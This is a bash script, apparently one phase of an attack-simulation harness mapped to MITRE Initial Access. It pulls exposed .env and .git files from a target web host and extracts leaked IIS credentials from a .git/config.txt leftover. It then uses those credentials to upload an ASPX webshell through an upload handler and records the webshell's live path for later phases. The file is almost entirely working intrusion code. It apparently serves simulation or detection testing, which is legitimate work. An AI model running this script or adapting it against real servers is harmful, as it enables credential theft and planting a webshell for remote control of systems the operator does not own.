#!/bin/bash
#
# Phase 2 - Initial Access (MITRE TA0001)
#
# 1. Follow up on what recon surfaced: the empty .env files, .git/HEAD, then the
#    .git/config.txt leftover that leaks the iis_user credentials.
# 2. The upload endpoint (televersement.ashx) is the only page behind IIS Basic auth: probe it
#    anonymously (401), then upload the ASPX webshell WITH the leaked credentials (200,
#    cs-username=iis_user, 4624 type 8 on FILESERVER), and record its server-side name so
#    later phases can drive it (the webshell itself runs as the app pool, anonymously).
#
# The webshell name is written to $OUT/webshell_name (NOT returned on stdout -
# the old script did `return "$filename"`, which is invalid for a string and
# also captured run.sh's logging noise).
#
# Env (from run.sh): WEB_HOST, SIM_ROOT, OUT, IIS_USER, IIS_PASS.

source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

WEB_HOST="${1:-${WEB_HOST:-}}"
if [ -z "$WEB_HOST" ]; then
    err "no target (set WEB_HOST or pass it as \$1)"
    exit 1
fi
WEBSHELL_SRC="${WEBSHELL_SRC:-$SIM_ROOT/files/webshell.aspx}"

step "browsing pages / pulling exposed dev files from http://$WEB_HOST/"
pages=( "/" "/upload.html" "/.env" "/.env.prod" "/.env.dev" "/.git/HEAD" "/.git/config.txt" )
for page in "${pages[@]}"; do
    log "GET $page"
    curl -s --max-time 15 "http://${WEB_HOST}${page}" -o "$OUT/grab_$(echo "$page" | tr '/.' '__').txt" \
        || warn "GET $page failed (continuing)"
done

# Surface the leaked creds in the log (they open the upload endpoint below).
leaked="$OUT/grab__.git_config.txt.txt"
if [ -f "$leaked" ]; then
    log "leaked web app config retrieved:"
    grep -iE 'user|password' "$leaked" 2>/dev/null | sed 's/^/    /' || true
fi

if [ ! -f "$WEBSHELL_SRC" ]; then
    err "webshell source missing: $WEBSHELL_SRC"
    exit 1
fi

step "probing televersement.ashx anonymously (expected 401)"
code="$(curl -s --max-time 15 -o /dev/null -w '%{http_code}' -X POST \
        "http://${WEB_HOST}/televersement.ashx" -F "file=@${WEBSHELL_SRC}")"
log "anonymous POST /televersement.ashx -> HTTP $code"

step "uploading webshell via televersement.ashx as ${IIS_USER} (leaked creds)"
response="$(curl -s --max-time 30 -u "${IIS_USER}:${IIS_PASS}" -X POST \
            "http://${WEB_HOST}/televersement.ashx" -F "file=@${WEBSHELL_SRC}")"
log "televersement.ashx response: $response"

# response looks like {"ok":true,"file":"<guid>_webshell.aspx"}
filename="$(printf '%s' "$response" | jq -r '.file' 2>/dev/null)"
if [ -z "$filename" ] || [ "$filename" = "null" ]; then
    # jq may be absent / response malformed; fall back to a grep.
    filename="$(printf '%s' "$response" | grep -oE '[0-9a-fA-F-]{36}_webshell\.aspx' | head -n1)"
fi

if [ -z "$filename" ]; then
    err "could not determine uploaded webshell name from response"
    exit 1
fi

printf '%s\n' "$filename" > "$OUT/webshell_name"
log "webshell live at http://${WEB_HOST}/uploads/${filename}"
